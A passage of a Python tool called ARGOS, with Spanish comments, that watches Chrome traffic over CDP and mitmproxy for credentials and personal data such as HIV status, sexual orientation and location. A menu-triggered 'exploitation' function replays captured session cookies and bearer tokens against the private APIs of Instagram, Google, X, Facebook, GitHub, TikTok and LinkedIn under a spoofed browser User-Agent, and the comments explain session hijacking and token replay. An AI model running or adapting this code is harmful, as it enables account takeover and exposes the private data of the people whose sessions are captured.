        if source and "set-cookie" in source.lower():
            return True, "Valor en Set-Cookie header — token de sesión/autenticación, no wallet Bitcoin"
        # Wallets en dominios de reproductores multimedia → donación del creador, no del objetivo
        host = urlparse(url).netloc.lower()
        if any(d in host for d in _MEDIA_PLAYER_DOMAINS):
            return True, f"Dirección de wallet en reproductor multimedia ({host}) — dirección de donación del creador, no del objetivo"
        # Dominios de redes sociales y apps — tokens/IDs que coinciden con formato Base58
        _SOCIAL_APP_DOMAINS = (
            "grindr.com", "tinder.com", "badoo.com", "bumble.com", "hinge.co",
            "instagram.com", "twitter.com", "x.com", "facebook.com", "tiktok.com",
            "reddit.com", "snapchat.com", "discord.com", "telegram.org",
            "linkedin.com", "pinterest.com", "tumblr.com",
        )
        if any(d in host for d in _SOCIAL_APP_DOMAINS):
            return True, f"String Base58 en API de red social/app ({host}) — probablemente share token o ID, no wallet Bitcoin real"

    elif pat_id == "adtech_tracker":
        # Nombres de adtech en archivos locale/i18n → labels de traducción, no SDKs reales
        # Ej: "adjust" en locale-en.js es un string de UI ("Adjust settings"), no el SDK Adjust
        url_lower = url.lower()
        if any(kw in url_lower for kw in ("locale", "i18n", "lang/", "locales/", "translations")):
            return True, "Nombre de adtech en archivo locale/i18n — label de traducción, no SDK real"

    elif pat_id == "gcp_api_key":
        # GCP keys en JS de primera parte (Google) → expected
        host = urlparse(url).netloc.lower()
        if "google" in host or "googleapis.com" in host:
            return True, "Clave Google Cloud en dominio de Google — uso legítimo, no exposición"

    elif pat_id == "stripe_key":
        # Stripe test keys son de bajo riesgo
        if val.startswith("pk_test_") or val.startswith("sk_test_"):
            return True, "Clave Stripe de TEST — solo funciona en modo prueba, no hay riesgo financiero real"

    elif pat_id == "oauth_refresh_token":
        # Refresh tokens en JS bundles → hardcodeados, no del usuario
        if is_js:
            return True, "Refresh token en bundle JS — hardcodeado, no del objetivo"

    # ── Nuevos filtros FP (post-sesión 2026-06-17) ──

    return False, ""


# ── Colores ANSI ──
R  = "\033[91m"; Y  = "\033[93m"; G  = "\033[92m"; C  = "\033[96m"
GR = "\033[90m"; B  = "\033[1m";  X  = "\033[0m"

def _col_severity(sev):
    return {"critical": R, "high": Y, "medium": G, "low": GR, "info": GR}.get(sev, GR)


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  ⚠️  PARTE CRÍTICA 5: Explotación de credenciales capturadas  ║
# ║  ──────────────────────────────────────────────────────────── ║
# ║  Por qué importa:                                            ║
# ║  Capturar una cookie de sesión no es el ataque — es el        ║
# ║  primer paso. El ataque real es USAR esa cookie para acceder   ║
# ║  a datos privados. Un atacante no se queda mirando un          ║
# ║  informe: coge la cookie y hace                               ║
# ║  requests.get(api_url, cookies=stolen_cookie).                ║
# ║  Sin esto, ARGOS muestra credenciales pero no demuestra       ║
# ║  que son explotables.                                         ║
# ║                                                               ║
# ║  Qué pasa sin esto: Tienes un informe que dice "cookie de     ║
# ║  sesión encontrada" pero no puedes demostrar que con esa       ║
# ║  cookie se puede acceder a datos privados. Es como tener la    ║
# ║  llave de una puerta pero nunca probar si abre.                ║
# ║                                                               ║
# ║  De dónde sacan estos datos los atacantes:                   ║
# ║  - Session hijacking: roban cookie → impersonan al usuario    ║
# ║  - Token replay: roban JWT/Bearer → acceden a APIs privadas   ║
# ║  - Cookie theft via XSS: inyectan JS → roban cookie → API     ║
# ║  - Credential stuffing: prueban creds capturadas en otros sites║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

# ── Endpoints conocidos por servicio ──
# Cada servicio tiene endpoints que devuelven datos privados
# cuando se les envía la cookie/token correcta.

KNOWN_ENDPOINTS = {
    "instagram.com": {
        "sessionid": [
            {"url": "https://www.instagram.com/api/v1/users/self/", "label": "Perfil privado", "method": "GET"},
            {"url": "https://www.instagram.com/api/v1/feed/saved/", "label": "Posts guardados", "method": "GET"},
        ],
        "csrftoken": [
            {"url": "https://www.instagram.com/api/v1/users/self/", "label": "Perfil privado (CSRF)", "method": "GET"},
        ],
    },
    "google.com": {
        "bearer": [
            {"url": "https://www.googleapis.com/oauth2/v1/userinfo", "label": "Datos de cuenta Google", "method": "GET"},
            {"url": "https://www.googleapis.com/oauth2/v1/tokeninfo", "label": "Info del token", "method": "GET"},
        ],
    },
    "twitter.com": {
        "bearer": [
            {"url": "https://api.twitter.com/1.1/account/verify_credentials.json", "label": "Credenciales de cuenta", "method": "GET"},
        ],
        "ct0": [
            {"url": "https://api.twitter.com/1.1/account/verify_credentials.json", "label": "Credenciales (ct0)", "method": "GET"},
        ],
    },
    "x.com": {
        "bearer": [
            {"url": "https://api.x.com/1.1/account/verify_credentials.json", "label": "Credenciales de cuenta X", "method": "GET"},
        ],
        "ct0": [
            {"url": "https://api.x.com/1.1/account/verify_credentials.json", "label": "Credenciales X (ct0)", "method": "GET"},
        ],
    },
    "facebook.com": {
        "c_user": [
            {"url": "https://www.facebook.com/api/graphql/", "label": "Datos de perfil Facebook", "method": "GET"},
        ],
    },
    "github.com": {
        "bearer": [
            {"url": "https://api.github.com/user", "label": "Perfil GitHub", "method": "GET"},
            {"url": "https://api.github.com/user/emails", "label": "Emails GitHub", "method": "GET"},
            {"url": "https://api.github.com/user/repos", "label": "Repositorios privados", "method": "GET"},
        ],
    },
    "tiktok.com": {
        "sessionid": [
            {"url": "https://www.tiktok.com/api/user/detail/?aid=1988&app_name=tiktok_web", "label": "Perfil privado TikTok", "method": "GET"},
        ],
        "s_v_web_id": [
            {"url": "https://www.tiktok.com/api/user/detail/?aid=1988&app_name=tiktok_web", "label": "Perfil TikTok (s_v_web_id)", "method": "GET"},
        ],
    },
    "linkedin.com": {
        "bearer": [
            {"url": "https://www.linkedin.com/voyager/api/me/", "label": "Perfil LinkedIn (voyager API)", "method": "GET"},
            {"url": "https://www.linkedin.com/voyager/api/identity/profiles/me/", "label": "Perfil detallado LinkedIn", "method": "GET"},
        ],
        "JSESSIONID": [
            {"url": "https://www.linkedin.com/voyager/api/me/", "label": "Sesion LinkedIn (JSESSIONID)", "method": "GET"},
        ],
        "li_at": [
            {"url": "https://www.linkedin.com/voyager/api/me/", "label": "Sesion LinkedIn (li_at)", "method": "GET"},
        ],
    },
}


def _secs_human(secs):
    """Segundos → texto humano corto (d/h/m)."""
    try:
        secs = int(secs)
    except Exception:
        return "?"
    if secs >= 86400:
        return f"{secs//86400}d {(secs%86400)//3600}h"
    if secs >= 3600:
        return f"{secs//3600}h {(secs%3600)//60}m"
    return f"{secs//60}m"


def enrich_jwt_finding(f):
    """v3.2 — Decodifica el JWT de un hallazgo y convierte el token en intel:
    alg (flag si no firmado), claims útiles y VIDA DE LA SESIÓN (exp-iat),
    que es la métrica de peligro real: cuánto dura una sesión robada."""
    val = str(f.get("value", ""))
    parts = val.split(".")
    if len(parts) != 3:
        return
    try:
        def _b64(p):
            pad = (4 - len(p) % 4) % 4
            p += "=" * pad
            return json.loads(base64.urlsafe_b64decode(p))
        hdr = _b64(parts[0])
        pay = _b64(parts[1])
    except Exception:
        return
    f["jwt_alg"] = hdr.get("alg", "?")
    _claim_keys = ("iss", "aud", "sub", "uid", "user_id", "email", "scope", "scopes", "iat", "exp")
    f["jwt_claims"] = {k: pay[k] for k in _claim_keys if k in pay}
    iat, exp = pay.get("iat"), pay.get("exp")
    if isinstance(iat, (int, float)) and isinstance(exp, (int, float)):
        _life = exp - iat
        f["jwt_session_life"] = _secs_human(_life)
        _rest = exp - time.time()
        if _rest > 0:
            f["jwt_window"] = f"roba la sesión hoy y vale {_secs_human(_rest)} más"
        else:
            f["jwt_window"] = "ya expirado"
    if str(f.get("jwt_alg", "")).lower() == "none":
        f["severity"] = "critical"
        f["score"] = 10
        f["explain"] = "JWT SIN FIRMA (alg=none): cualquiera puede forjar el payload. Token inútil como defensa."
    elif str(f.get("jwt_alg", "")).lower().startswith("hs256"):
        f["explain"] += " Firma HS256: si el secreto sale en algún bundle/JS, el token se falsifica."
    # La métrica de peligro real va en explain → sale en TODOS los informes
    if f.get("jwt_window"):
        f["explain"] += f" Vida de sesión del token: {f.get('jwt_session_life','?')}; {f['jwt_window']}."
    elif f.get("jwt_session_life"):
        f["explain"] += f" Vida de sesión del token: {f['jwt_session_life']}."


def decode_jwt_payload(token):
    """Decodifica el payload de un JWT sin verificar firma."""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        payload_b64 = parts[1]
        # Añadir padding si falta
        padding = 4 - len(payload_b64) % 4
        if padding != 4:
            payload_b64 += "=" * padding
        import base64
        payload_bytes = base64.urlsafe_b64decode(payload_b64)
        payload = json.loads(payload_bytes)
        if "exp" in payload:
            exp_ts = int(payload["exp"])
            now_ts = time.time()
            payload["_exp_human"] = datetime.utcfromtimestamp(exp_ts).strftime("%Y-%m-%d %H:%M UTC")
            remaining = exp_ts - now_ts
            if remaining < 0:
                payload["_exp_status"] = f"EXPIRADO hace {abs(int(remaining))//3600}h {abs(int(remaining))%3600//60}m — NO explotable"
            elif remaining < 3600:
                payload["_exp_status"] = f"Expira en {int(remaining)//60}m — URGENTE, actuar ahora"
            elif remaining < 86400:
                payload["_exp_status"] = f"Expira en {int(remaining)//3600}h — ventana de explotacion activa"
            else:
                payload["_exp_status"] = f"Expira en {int(remaining)//86400}d — token de larga duracion"
        return payload
    except Exception:
        return None


def exploit_credentials(findings, storage_findings):
    """
    PARTE CRÍTICA 5: Toma las credenciales capturadas y prueba contra APIs conocidas.
    NO se ejecuta automáticamente — solo desde el menú secundario.
    """
    exploit_results = []

    # ── 1. Recopilar credenciales de los findings ──
    cookies_by_domain = {}
    tokens_by_type = {}

    for f in findings:
        ownership = f.get("ownership", "own")
        severity = f.get("severity", "info")
        # Solo explotar hallazgos expuestos o de sesión propia (para demo)
        if severity in ("critical", "high", "medium") or ownership == "own_session":
            fid = f.get("type", "")
            val = f.get("value", "")
            url = f.get("url", "")
            source = f.get("source", "")

            try:
                domain = urlparse(url).netloc.lower()
            except Exception:
                domain = ""

            # Cookies de sesión
            if "cookie" in fid.lower() or "session" in fid.lower():
                if domain not in cookies_by_domain:
                    cookies_by_domain[domain] = []
                cookies_by_domain[domain].append({"value": val, "source": source, "url": url})

            # Bearer tokens
            if "bearer" in fid.lower():
                if "bearer" not in tokens_by_type:
                    tokens_by_type["bearer"] = []
                tokens_by_type["bearer"].append({"value": val, "url": url, "domain": domain})

    # ── 2. Recopilar cookies del browser storage ──
    for sf in storage_findings:
        stype = sf.get("type", "")
        severity = sf.get("severity", "")
        if stype == "cookie":
            domain = sf.get("domain", "").lstrip(".")
            if domain not in cookies_by_domain:
                cookies_by_domain[domain] = []
            cookies_by_domain[domain].append({
                "value": sf.get("value_preview", ""),
                "name": sf.get("label", "").split(": ")[-1] if ": " in sf.get("label", "") else "",
                "severity": severity,
            })

    # ── 3. Decodificar JWTs encontrados ──
    jwt_payloads = []
    for f in findings:
        if "jwt" in f.get("type", "").lower():
            payload = decode_jwt_payload(f.get("value", ""))
            if payload:
                jwt_payloads.append({"token_preview": f["value"][:50], "payload": payload})
    for sf in storage_findings:
        val = sf.get("value_preview", "")
        if val.startswith("eyJ"):
            payload = decode_jwt_payload(val)
            if payload:
                jwt_payloads.append({"token_preview": val[:50], "payload": payload})

    # ── 4. Probar credenciales contra endpoints conocidos ──
    print(f"\n{B}{'='*60}{X}")
    print(f"  {R}⚠  EXPLOTACIÓN DE CREDENCIALES CAPTURADAS{X}")
    print(f"  {Y}Esto demuestra qué puede hacer un atacante con las credenciales.{X}")
    print(f"  {GR}Solo se prueban endpoints de lectura (GET). No se modifica nada.{X}")
    print(f"{B}{'='*60}{X}")

    # ── 4a. Cookies contra endpoints conocidos ──
    for domain, cookie_list in cookies_by_domain.items():
        for known_domain, endpoints_map in KNOWN_ENDPOINTS.items():
            if known_domain not in domain:
                continue
            for cookie_type, endpoint_list in endpoints_map.items():
                for ep in endpoint_list:
                    try:
                        req = urllib.request.Request(ep["url"])
                        # Construir cookie header — valor completo, sin truncar
                        cookie_str = "; ".join(
                            f"{c.get('name', 'session')}={c.get('value', c.get('value_preview', ''))}"
                            for c in cookie_list[:3]
                        )
                        req.add_header("Cookie", cookie_str)
                        req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")
                        req.add_header("Accept", "application/json, text/html, */*")
                        resp = urllib.request.urlopen(req, timeout=8)
                        status = resp.getcode()
                        body = resp.read(4096).decode("utf-8", errors="replace")
                        # Verificar que es JSON con datos reales, no HTML de login
                        body_stripped = body.strip()
                        is_html_response = (body_stripped.startswith("<!") or
                                           body_stripped.lower().startswith("<html") or
                                           body_stripped.lower().startswith("<!doctype"))
                        if status == 200 and len(body) > 20 and not is_html_response:
                            print(f"\n  {R}[!] ACCESO CON CREDENTIAL{X} — {ep['label']}")
                            print(f"    {C}URL:{X} {ep['url'][:80]}")
                            print(f"    {Y}Dominio:{X} {domain}")
                            print(f"    {G}Status:{X} {status} — Datos accesibles ({len(body)} bytes)")
                        else:
                            exploit_results.append({
                                "type": "credential_exploit",
                                "credential": "cookie",
                                "endpoint": ep["url"],
                                "label": ep["label"],
                                "domain": domain,
                                "status": status,
                                "accessible": False,
                            })
                    except urllib.error.HTTPError as e:
                        status = e.code
                        exploit_results.append({
                            "type": "credential_exploit",
                            "credential": "cookie",
                            "endpoint": ep["url"],
                            "label": ep["label"],
                            "domain": domain,
                            "status": status,
                            "accessible": False,
                        })
                        if status in (401, 403):
                            print(f"  {GR}✗ Cookie rechazada ({status}) — {ep['label']}{X}")
                    except Exception:
                        pass

    # ── 4b. Bearer tokens contra endpoints conocidos ──
    for token_type, token_list in tokens_by_type.items():
        for token_info in token_list:
            token_val = token_info["value"]
            domain = token_info.get("domain", "")
            for known_domain, endpoints_map in KNOWN_ENDPOINTS.items():
                if known_domain not in domain:
                    continue
                for ep_type, endpoint_list in endpoints_map.items():
                    if ep_type != "bearer":
                        continue
                    for ep in endpoint_list:
                        try:
                            req = urllib.request.Request(ep["url"])
                            req.add_header("Authorization", f"Bearer {token_val}")
                            req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")
                            req.add_header("Accept", "application/json, */*")
                            resp = urllib.request.urlopen(req, timeout=8)
                            status = resp.getcode()
                            body = resp.read(4096).decode("utf-8", errors="replace")
                            # Verificar que es JSON, no HTML de login
                            body_stripped_b = body.strip()
                            is_html_b = (body_stripped_b.startswith("<!") or
                                        body_stripped_b.lower().startswith("<html") or
                                        body_stripped_b.lower().startswith("<!doctype"))
                            if status == 200 and len(body) > 20 and not is_html_b:
                                print(f"\n  {R}[!] ACCESO CON TOKEN{X} — {ep['label']}")
                                print(f"    {C}URL:{X} {ep['url'][:80]}")
                                print(f"    {Y}Dominio:{X} {domain}")
                                print(f"    {G}Status:{X} {status} — Datos accesibles ({len(body)} bytes)")
                            else:
                                exploit_results.append({
                                    "type": "credential_exploit",
                                    "credential": "bearer",
                                    "endpoint": ep["url"],
                                    "label": ep["label"],
                                    "domain": domain,
                                    "status": status,
                                    "accessible": False,
                                })
                        except urllib.error.HTTPError as e:
                            status = e.code
                            exploit_results.append({
                                "type": "credential_exploit",
                                "credential": "bearer",
                                "endpoint": ep["url"],
                                "label": ep["label"],
                                "domain": domain,
                                "status": status,
                                "accessible": False,
                            })
                            if status in (401, 403):
                                print(f"  {GR}✗ Token rechazado ({status}) — {ep['label']}{X}")
                        except Exception:
                            pass

    # ── 5. Mostrar JWTs decodificados ──
    if jwt_payloads:
        print(f"\n  {Y}JWTs DECODIFICADOS:{X}")
        for jp in jwt_payloads:
            print(f"    Token: {jp['token_preview']}...")
            for key, val in jp["payload"].items():
                val_str = str(val)[:80]
                print(f"      {C}{key}:{X} {val_str}")
            exploit_results.append({
                "type": "jwt_decoded",
                "token_preview": jp["token_preview"],
                "payload": jp["payload"],
                "accessible": None,
            })

    # ── 6. Guardar resultados de explotación ──
    if exploit_results:
        with open(OUTPUT_DIR / "exploit_results.json", "w", encoding="utf-8") as f:
            json.dump(exploit_results, f, ensure_ascii=False, indent=2)
        accessible = [r for r in exploit_results if r.get("accessible") is True]
        blocked = [r for r in exploit_results if r.get("accessible") is False]
        print(f"\n  {B}Resultado:{X} {G}{len(accessible)} endpoints accesibles{X}, {R}{len(blocked)} bloqueados{X}")
        print(f"  Guardado en {OUTPUT_DIR / 'exploit_results.json'}")
    else:
        print(f"\n  {GR}No se encontraron credenciales explotables en los endpoints probados.{X}")

    print(f"{'='*60}\n")
    return exploit_results


def show_exploit_menu(findings, storage_findings):
    """Menú secundario para explotación de credenciales. No se ejecuta automáticamente."""
    print(f"\n{B}{'='*60}{X}")
    print(f"  {Y}⚠  MENÚ DE EXPLOTACIÓN{X}")
    print(f"  Esto prueba las credenciales capturadas contra APIs conocidas.")
    print(f"  Solo hace peticiones GET (lectura). No modifica nada.")
    print(f"{B}{'='*60}{X}")

    # Contar credenciales disponibles
    n_cookies = sum(1 for f in findings if "cookie" in f.get("type", "").lower() or "session" in f.get("type", "").lower())
    n_cookies += sum(1 for s in storage_findings if s.get("type") == "cookie")
    n_tokens = sum(1 for f in findings if "bearer" in f.get("type", "").lower() or "jwt" in f.get("type", "").lower())
    n_api_keys = sum(1 for f in findings if "api" in f.get("type", "").lower() and f.get("severity") in ("high", "critical"))

    print(f"\n  Credenciales capturadas:")
    print(f"    Cookies de sesión:    {n_cookies}")
    print(f"    Tokens (Bearer/JWT):  {n_tokens}")
    print(f"    API keys expuestas:  {n_api_keys}")

    if n_cookies + n_tokens + n_api_keys == 0:
        print(f"\n  {GR}No hay credenciales para probar. Ejecuta ARGOS primero en un sitio con sesión.{X}")
        return

    try:
        choice = input(f"\n  {B}¿Probar credenciales contra endpoints conocidos? (s/n): {X}").strip().lower()
    except (EOFError, KeyboardInterrupt):
        print()
        return

    if choice in ("s", "si", "sí", "y", "yes"):
        exploit_credentials(findings, storage_findings)
    else:
        print(f"  {GR}Omitido.{X}")


# ── Función principal ──

def run_argos(target_url=None, domain_filter=None, stop_flag=None, on_finding=None,
              on_storage=None,
              clean_start=False, proxy_mode=False, skip_exploit_menu=False,
              devtools_mode=False, hook_eval=False, mobile=None, deobfuscate=False,
              fresh_chrome=False):
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    _inv_reset()   # inventarios estructurados de ESTA sesión
    argos_repeater.reset_queue()   # la lista del Repeater empieza con ESTA sesión
    # Snapshot para el diff de sesiones: qué carpetas existían ANTES de empezar
    _sess = OUTPUT_DIR / "sessions"
    _SESSION_DIRS_BEFORE[:] = sorted([d.name for d in _sess.iterdir() if d.is_dir()]) if _sess.exists() else []
    findings = []
    security_findings = []
    storage_findings = []
    dating_profiles = []
    pending = {}
    pending_ws = {}   # requestId → URL para WebSocket
    body_q = []
    resp_ct = {}      # requestId → content-type (para filtrar FPs)
    cmd_id = [2000]
    seen_urls = set()
    seen_sec_domains = set()
    _scan_lock = threading.Lock()   # protege seen_urls y findings entre CDP y proxy
    if stop_flag is None:
        stop_flag = [False]

    # Variables de proxy (se rellenan más abajo si proxy_mode=True)
    _proxy_proc   = None
    _pport        = None   # puerto de mitmproxy; se reserva ANTES del Popen de Chrome
    _proxy_queue  = None
    _proxy_offset = 0

    # ── Pivot opcional: cola de tareas pendientes de investigar (emails/teléfonos).
    # Desactivado por defecto. Se activa definiendo la variable de entorno
    # ARGOS_PIVOT_QUEUE con la ruta de un JSON [{field, value, source}, ...].
    _pivot_env = os.environ.get("ARGOS_PIVOT_QUEUE")
    if _pivot_env:
        _pivot_file = Path(_pivot_env)
        if _pivot_file.exists():
            try:
                _pivot_data = json.loads(_pivot_file.read_text(encoding="utf-8"))
                if _pivot_data:
                    print(f"\n  {Y}[PIVOT] {len(_pivot_data)} entrada(s) pendientes en {_pivot_file.name}{X}")
                    for _e in _pivot_data[:5]:
                        print(f"    {_e.get('field','?')}: {str(_e.get('value',''))[:60]}  [{_e.get('source','')}]")
                    if len(_pivot_data) > 5:
                        print(f"    ... y {len(_pivot_data) - 5} mas")
            except Exception:
                pass

    def add_finding(f):
        with _scan_lock:
            findings.append(f)
        if on_finding:
            on_finding(f)

    def scan(text, source, url, is_response=False, content_type=""):
        if not text or len(text) < 4:
            return
        ownership = classify_finding(url, source, is_response)
        for pat in PATTERNS:
            # Saltar patrones que no corresponden al contexto
            if pat["context"] == "response" and not is_response:
                continue
            if pat["context"] == "own" and is_response:
                continue

            for m in pat["regex"].findall(text):
                val = m if isinstance(m, str) else (next((x for x in m if x), "") if isinstance(m, tuple) else str(m))
                val = val.strip()
                if len(val) < 3 or val.lower() in ("null", "true", "false", "none", "undefined"):
                    continue
                # Descartar labels de campos (ej: "Contraseña" como valor = falso positivo)
                if val.lower().strip() in PASSWORD_LABEL_WORDS:
                    continue
                # ── Deduplicación ──
                # PII pura: dedup por valor solamente — el mismo dato en 5 URLs distintas es 1 hallazgo
                # Credenciales (JWT, cookie): dedup por valor+URL — el contexto importa
                _PII_DEDUP_IDS = {
                    "email", "aws_key", "dni_nie_es", "iban_es", "ip_address",
                    "eth_wallet", "btc_wallet", "gcp_api_key", "stripe_key",
                    "sendgrid_key", "twilio_sid",
                    # Datos sensibles: misma coords/status/orientación en N respuestas = 1 hallazgo
                    "precise_location_exfil", "hiv_status_exfil",
                    "sexual_orientation_exfil", "ethnicity_exfil",
                    # Adtech: mismo SDK detectado en varios JS = 1 hallazgo (case-insensitive via .lower())
                    "adtech_tracker",
                    # Tarjetas: misma PAN en múltiples respuestas = 1 hallazgo
                    "credit_card",
                    # JWT: mismo token devuelto en varias respuestas = 1 hallazgo
                    "jwt_in_response",
                }
                if pat["id"] in _PII_DEDUP_IDS:
                    dedup_sig = f"{pat['id']}:{val.lower()}"
                else:
                    dedup_sig = f"{pat['id']}:{val}:{url}"
                with _scan_lock:
                    if dedup_sig in seen_urls:
                        continue
                    seen_urls.add(dedup_sig)

                # ── Ajustar score según contexto ──
                effective_score = pat["score"]
                if ownership == "own":
                    effective_score = min(pat["score"], 4)
                    severity = "own_session"
                else:
                    severity = pat.get("severity", "medium")

                finding = {
                    "type": pat["label"],
                    "score": effective_score,
                    "severity": severity,
                    "ownership": ownership,
                    "value": val,              # VALOR COMPLETO — sin truncar
                    "value_display": val[:120] + ("…" if len(val) > 120 else ""),  # preview corto
                    "source": source,
                    "url": url,                # URL COMPLETA — sin truncar
                    "url_display": url[:100] + ("…" if len(url) > 100 else ""),  # preview corto
                    "timestamp": datetime.now().strftime("%H:%M:%S"),
                    "explain": pat.get("explain", ""),
                }
                fp_suspect, fp_reason = check_false_positive(pat["id"], val, url, content_type, source)
                if fp_suspect:
                    finding["fp_suspect"] = True
                    finding["fp_reason"] = fp_reason
                # v3.2 — JWT: decodificar → alg/claims/vida de sesión (intel que el token crudo no da)
                if pat["id"] == "jwt_in_response" or (pat["id"] == "bearer_in_request" and "eyJ" in val):
                    try:
                        if not val.startswith("eyJ"):
                            _ix = val.find("eyJ")
                            finding["value"] = val[_ix:]  # quita "Bearer " y similares
                        enrich_jwt_finding(finding)
                    except Exception:
                        pass
                add_finding(finding)

                col = _col_severity(severity)
                own_tag = " [PROPIA]" if ownership == "own" else " [EXPUESTA]"
                fp_tag = f" {GR}[FP: {fp_reason}]{X}" if fp_suspect else ""
                print(f"\n{col}{B}[{effective_score}/10] {pat['label']}{own_tag}{fp_tag}{X}")
                print(f"  {C}Valor:{X}  {val[:120]}{'…' if len(val) > 120 else ''}")
                print(f"  {GR}Fuente: {source} | {url[:100]}{'…' if len(url) > 100 else ''}{X}")
                if pat.get("explain"):
                    print(f"  {Y}→ {pat['explain']}{X}")

    # ── 1. Chrome con CDP ──
    # Elegir perfil de Chrome: normal (con sesiones) o limpio (sin nada)
    chrome_profile = CHROME_USER_CLEAN if clean_start else CHROME_USER
    chrome_pid = None  # PID del proceso Chrome lanzado por ARGOS (None si ya existía)
    cdp_port = CDP_PORT  # Puerto real que usaremos (puede cambiar si 9222 está ocupado)

    def _cdp_is_real(port):
        """Comprueba si el puerto tiene CDP real (no solo algo escuchando)."""
        try:
            resp = urllib.request.urlopen(f"http://127.0.0.1:{port}/json/version", timeout=3)
            json.loads(resp.read())  # debe devolver JSON válido
            return True
        except Exception:
            return False

    if _cdp_is_real(CDP_PORT) and not fresh_chrome:
        print(f"  {G}Chrome CDP activo (:{CDP_PORT}){X}")
    else:
        # Puerto 9222 no tiene CDP real — puede estar ocupado por Chrome normal
        # o por cualquier otra cosa. Encontrar un puerto libre.
        profile_label = "LIMPIO" if clean_start else "con sesiones"
        print(f"  Lanzando Chrome ARGOS ({profile_label})...")
        if clean_start and os.path.exists(chrome_profile):
            shutil.rmtree(chrome_profile)
        os.makedirs(chrome_profile, exist_ok=True)

        # ── Matar Chrome ARGOS huérfano de sesiones anteriores ──
        # wmic está deprecated en Win11 24H2+ y falla silenciosamente, dejando
        # Chromes ARGOS vivos que roban el puerto CDP del siguiente run
        # ("No hay pestañas"). Usamos PowerShell + taskkill, que sí funciona.
        if sys.platform == "win32":
            try:
                # fresh_chrome: matar TODOS los Chrome con CDP (huérfanos de
                # sesiones anteriores) para que la ventana nueva sea la unica y
                # el usuario sepa en cual navegar. Si no, solo los del perfil ARGOS.
                _match = 'remote-debugging-port' if fresh_chrome else 'chrome-profile'
                _ps = ("Get-CimInstance Win32_Process -Filter \"Name='chrome.exe'\" | "
                       f"Where-Object {{ $_.CommandLine -match '{_match}' }} | "
                       "Select-Object -ExpandProperty ProcessId")
                _out = subprocess.run(
                    ['powershell', '-NoProfile', '-Command', _ps],
                    capture_output=True, text=True, timeout=15
                )
                _killed = 0
                for _line in _out.stdout.strip().splitlines():
                    _line = _line.strip()
                    if _line.isdigit():
                        subprocess.run(['taskkill', '/F', '/T', '/PID', _line],
                                       capture_output=True, timeout=5)
                        _killed += 1
                if _killed:
                    print(f"  {Y}Matados {_killed} Chrome(s) ARGOS huérfanos{X}")
                    time.sleep(1)
            except Exception:
                pass
        # ── Eliminar SingletonLock del perfil para que Chrome no se cierre solo ──
        # Ocurre cuando un proceso ARGOS anterior fue matado abruptamente (Ctrl+C,
        # pérdida de sesión) dejando el lockfile intacto.
        for _lockname in ("SingletonLock", "SingletonSocket", "SingletonCookie"):
            _lockpath = os.path.join(chrome_profile, _lockname)
            try:
                if os.path.exists(_lockpath):
                    os.remove(_lockpath)
            except Exception:
                pass

        # Si CDP_PORT está ocupado pero NO es CDP real, buscar puerto libre
        if fresh_chrome:
            # Siempre puerto libre: nunca reutilizar un CDP existente
            cdp_port = _find_free_port(CDP_PORT)
        elif not _cdp_is_real(CDP_PORT):
            # Algo ocupa 9222 sin ser CDP — usar puerto libre
            cdp_port = _find_free_port(CDP_PORT + 1)
            print(f"  {Y}Puerto {CDP_PORT} ocupado sin CDP — usando puerto {cdp_port}{X}")

        # Reservar el puerto de mitmproxy ANTES de lanzar Chrome, para poder
        # pasarle --proxy-server. (Si lo hiciéramos tras el Popen, Chrome no
        # enrutaria por mitm: no siempre relee el proxy del sistema a tiempo.)
        if proxy_mode and MITMPROXY_AVAILABLE:
            _pport = _find_free_port()
        flags = subprocess.CREATE_NEW_PROCESS_GROUP if sys.platform == "win32" else 0
        _chrome_args = [
            CHROME_PATH, f"--remote-debugging-port={cdp_port}",
            "--remote-allow-origins=*", f"--user-data-dir={chrome_profile}",
            # Usar el perfil Default directamente y saltar el profile-picker:
            # si el perfil ARGOS tiene activado el selector de perfiles, Chrome
            # abre chrome://profile-picker/ (tipo browser_ui, no "page") y ARGOS
            # no encuentra pestaña navegable -> crea un about:blank que nadie usa
            # y el usuario navega en la ventana del perfil real -> 0 captura.
            "--profile-directory=Default",
            # Silenciar prompts de Chrome en el perfil ARGOS:
            "--no-first-run", "--no-default-browser-check",
            "--disable-sync", "--disable-default-apps", "--no-experiments",
            "--disable-background-networking",
            "--disable-features=ChromeWhatsNewUI,ChromeLabs,Translate,ProfilePicker",
        ]
        if proxy_mode and _pport:
            # Forzar a Chrome a enrutar por mitmproxy (flag explícito).
            _chrome_args.append(f"--proxy-server=127.0.0.1:{_pport}")
        chrome_proc = subprocess.Popen(_chrome_args, creationflags=flags)
        chrome_pid = chrome_proc.pid
        for _ in range(30):
            try:
                if _cdp_is_real(cdp_port):
                    break
            except Exception:
                pass
            # Si Chrome murió, no seguir esperando
            if chrome_proc.poll() is not None:
                break
            time.sleep(1)
        else:
            _exit_code = chrome_proc.poll()
            print(f"  {R}ERROR: Chrome no arrancó con CDP (exit={_exit_code}).{X}")
            # Cleanup: matar Chrome si sigue vivo
            if chrome_proc.poll() is None:
                try:
                    chrome_proc.terminate()
                    chrome_proc.wait(timeout=3)
                except Exception:
                    pass
            return

    # ── 2. Conectar a pestaña ──
    # Esperar a que Chrome cree al menos una pestaña. Con perfil con sesiones
    # puede tardar en registrar la primera; si leemos demasiado pronto dice
    # "No hay pestañas" y ARGOS termina en 1s sin capturar nada.
    tabs = []
    for _ in range(20):
        try:
            _resp = urllib.request.urlopen(f"http://127.0.0.1:{cdp_port}/json/list", timeout=3)
            tabs = [t for t in json.loads(_resp.read()) if t.get("type") == "page"]
            if tabs:
                break
        except Exception:
            pass
        time.sleep(0.5)
    if not tabs:
        # Chrome arranco con CDP pero sin pestana: crear una via Target.createTarget
        # (endpoint browser-level) para tener algo a lo que engancharse.
        try:
            _v = json.loads(urllib.request.urlopen(
                f"http://127.0.0.1:{cdp_port}/json/version", timeout=3).read())
            _bws = ws_module.create_connection(_v["webSocketDebuggerUrl"], timeout=5)
            _bws.send(json.dumps({"id": 1, "method": "Target.createTarget",
                                  "params": {"url": "about:blank"}}))
